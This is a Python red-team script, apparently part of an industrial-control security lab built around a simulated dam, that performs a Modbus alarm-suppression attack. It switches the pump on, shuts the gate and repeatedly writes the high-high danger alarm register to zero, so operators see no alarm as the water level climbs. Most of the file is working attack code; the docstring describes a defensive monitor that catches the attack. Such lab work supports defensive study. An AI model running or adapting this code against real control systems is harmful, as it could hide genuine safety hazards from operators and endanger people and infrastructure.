#!/usr/bin/env python3
"""
RED TEAM — Attack 5: Alarm Suppression.

MITRE ATT&CK for ICS: T0878 Alarm Suppression (plus T0831 Manipulation of
Control to drive the level up). This is DISTINCT from Attack 2 (Manipulation of
View, T0832): A2 falsifies the reported LEVEL value; A5 lets the level read
truthfully but SUPPRESSES the high-high DANGER ALARM (reg 16) so it never
annunciates — the operator sees a true, rising level but no alarm draws their eye.

  1. Drive the reservoir up (pump on, gate shut) so the TRUE level crosses the
     danger line — the PLC would normally raise the reg-16 danger alarm.
  2. Continuously write reg 16 (DANGER_ALARM) = 0, faster than the PLC re-asserts
     it, so the alarm stays dark while the plant really is in danger.

On an undefended dam the suppressed alarm simply never fires. On HIGH DAM the
Alarm-Integrity monitor (defense/alarm_monitor.py) compares the true level
(reg 0) against the alarm (reg 16) and detects that a danger condition is live
while its alarm is cleared — a suppressed alarm.

(The PLC's own safety trip at reg 6 is NOT inhibited here, so the level is still
capped near the danger line; A5 is about hiding the danger, not overflowing —
that is Attack 4.)

Everything printed is REAL (read back over Modbus).
Written for Python 3.6.3 (ControlThings VM). Stdlib only, raw-socket Modbus.

Usage:
    python3 attack5_alarm_suppression.py 192.168.84.153
    python3 attack5_alarm_suppression.py 127.0.0.1 --port 5020 --hold 12
"""

import argparse
import socket
import struct
import sys
import time

R_PUMP, R_GATE = 1, 2
R_LEVEL = 0
R_DANGER_ALARM = 16
DANGER_LEVEL = 90.0


class ModbusError(Exception):
    pass


def _recv_exactly(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ModbusError("connection closed mid-response")
        buf += chunk
    return buf


def _txn(sock, pdu, tid, unit):
    mbap = struct.pack(">HHHB", tid, 0, len(pdu) + 1, unit)
    sock.sendall(mbap + pdu)
    header = _recv_exactly(sock, 6)
    _tid, _proto, length = struct.unpack(">HHH", header)
    body = _recv_exactly(sock, length)
    fc = body[1]
    if fc & 0x80:
        raise ModbusError("Modbus exception, code %d" % body[2])
    return body


def read_one(sock, addr, unit=1, tid=1):
    body = _txn(sock, struct.pack(">BHH", 0x03, addr, 1), tid, unit)
    bc = body[2]
    return struct.unpack(">H", body[3:3 + bc])[0]


def write_single(sock, addr, value, unit=1, tid=1):
    _txn(sock, struct.pack(">BHH", 0x06, addr, value & 0xFFFF), tid, unit)


def main():
    ap = argparse.ArgumentParser(description="Attack 5: alarm suppression (T0878).")
    ap.add_argument("host", nargs="?", default="192.168.84.153")
    ap.add_argument("--port", type=int, default=5020)
    ap.add_argument("--unit", type=int, default=1)
    ap.add_argument("--hold", type=float, default=12.0)
    ap.add_argument("--interval", type=float, default=0.03)
    args = ap.parse_args()

    print("=" * 70)
    print(" RED TEAM — Attack 5: Alarm Suppression (T0878)")
    print(" Target %s:%d  — drive to danger, keep the danger alarm dark"
          % (args.host, args.port))
    print("=" * 70)

    s = socket.create_connection((args.host, args.port), timeout=3.0)
    s.settimeout(3.0)
    try:
        pre_true = read_one(s, R_LEVEL, unit=args.unit, tid=1) / 10.0
        pre_alarm = read_one(s, R_DANGER_ALARM, unit=args.unit, tid=2)
        print("\n[*] Pre-attack: true=%.1f%%  danger_alarm=%d\n" % (pre_true, pre_alarm))
        print("[1] driving the level up + suppressing reg 16 (danger alarm)...\n")

        t0 = time.time()
        tid = 10
        last_print = -1.0
        danger_dark = 0     # samples observed in danger with the alarm suppressed
        while time.time() - t0 < args.hold:
            write_single(s, R_PUMP, 1, unit=args.unit, tid=tid)
            write_single(s, R_GATE, 0, unit=args.unit, tid=tid + 1)
            write_single(s, R_DANGER_ALARM, 0, unit=args.unit, tid=tid + 2)   # SUPPRESS
            tid += 3
            true = read_one(s, R_LEVEL, unit=args.unit, tid=tid) / 10.0
            alarm = read_one(s, R_DANGER_ALARM, unit=args.unit, tid=tid + 1)
            tid += 2
            if true >= DANGER_LEVEL and alarm == 0:
                danger_dark += 1
            elapsed = time.time() - t0
            if elapsed - last_print >= 1.0:
                last_print = elapsed
                tag = "  <-- DANGER, alarm SUPPRESSED" if (true >= DANGER_LEVEL and alarm == 0) else ""
                print("    t=%5.1fs  true=%5.1f%%  danger_alarm=%d%s"
                      % (elapsed, true, alarm, tag))
            time.sleep(args.interval)

        final_true = read_one(s, R_LEVEL, unit=args.unit, tid=9998) / 10.0
        final_alarm = read_one(s, R_DANGER_ALARM, unit=args.unit, tid=9999)
        print("\n" + "-" * 70)
        if danger_dark > 0:
            print("[+] ATTACK 5: danger reached (peak-ish %.1f%%) with the alarm kept "
                  "DARK in %d samples." % (final_true, danger_dark))
            print("    The operator's high-high alarm never annunciated — only an")
            print("    independent Alarm-Integrity check (reg 0 vs reg 16) can catch it.")
        else:
            print("[-] Level did not reach danger within the hold (true=%.1f%%, "
                  "alarm=%d)." % (final_true, final_alarm))
        print("-" * 70)
        return 0 if danger_dark > 0 else 2
    finally:
        s.close()


if __name__ == "__main__":
    sys.exit(main())
